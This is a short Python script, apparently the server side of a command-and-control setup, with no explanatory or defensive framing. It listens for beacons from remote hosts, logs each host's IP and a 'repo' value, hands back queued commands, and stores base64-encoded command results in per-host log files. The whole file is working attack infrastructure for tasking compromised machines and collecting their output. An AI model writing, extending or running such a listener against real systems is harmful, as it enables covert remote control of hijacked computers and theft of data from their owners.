#!/usr/bin/env python3
import base64
from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse

TASKS = {}
HOSTS = {}


class BeaconHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        params = urllib.parse.parse_qs(parsed.query)
        host = params.get("h", [""])[0]

        if parsed.path == "/b":
            ip = params.get("i", [""])[0]
            repo = params.get("r", [""])[0]
            HOSTS[host] = {"ip": ip, "repo": repo}
            cmd = TASKS.pop(host, "")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(cmd.encode("utf-8"))
            return

        if parsed.path == "/r":
            raw_d = params.get("d", [""])[0]
            decoded = base64.urlsafe_b64decode(raw_d.encode("ascii"))
            with open(f"results_{host}.log", "ab") as fh:
                fh.write(decoded + b"\n")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")
            return

        self.send_response(404)
        self.end_headers()


def main():
    server = HTTPServer(("0.0.0.0", 8899), BeaconHandler)
    server.serve_forever()


if __name__ == "__main__":
    main()
